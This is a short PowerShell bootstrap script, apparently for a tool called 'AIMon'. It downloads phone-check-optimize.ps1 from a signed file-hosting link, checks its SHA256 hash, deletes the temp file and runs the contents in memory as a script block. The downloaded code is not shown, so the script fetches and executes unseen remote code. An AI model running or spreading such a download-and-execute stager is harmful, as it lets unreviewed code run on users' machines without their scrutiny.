$ErrorActionPreference = 'Stop'
$u = 'https://www.kimi.ai/apiv2-files/sign-obj/kimi-fs%2Ffiles%2Fblob%2Fa29f670a0d72a8dc2eb4ebfef928ee649136bc4300af43086359ab7381706eba?filename=phone-check-optimize.ps1&sig=CrV04f76sRoNImRSCKuRSpHhmwdonFrU1jeSnnKwqkA=&t=o'
$expected = 'a29f670a0d72a8dc2eb4ebfef928ee649136bc4300af43086359ab7381706eba'
$tmp = Join-Path ([IO.Path]::GetTempPath()) ('aimon-opt-' + [Guid]::NewGuid().ToString('N') + '.ps1')
$curlExe = (Get-Command curl -All -ErrorAction SilentlyContinue | Where-Object { $_.CommandType -eq 'Application' } | Select-Object -First 1).Source
$ok = $false
for ($i = 0; $i -lt 3 -and -not $ok; $i++) {
    try {
        if ($curlExe) { & $curlExe -fsSL --max-time 90 $u -o $tmp } else { Invoke-WebRequest -Uri $u -OutFile $tmp -UseBasicParsing -TimeoutSec 90 }
        if ((Test-Path $tmp) -and ((Get-FileHash $tmp -Algorithm SHA256).Hash.ToLower() -eq $expected)) { $ok = $true }
    } catch { Start-Sleep -Seconds 2 }
}
if (-not $ok) { throw 'AIMon: failed to download phone-check-optimize.ps1 or checksum mismatch' }
$code = [IO.File]::ReadAllText($tmp, [Text.Encoding]::UTF8)
Remove-Item $tmp -Force -ErrorAction SilentlyContinue
& ([ScriptBlock]::Create($code))
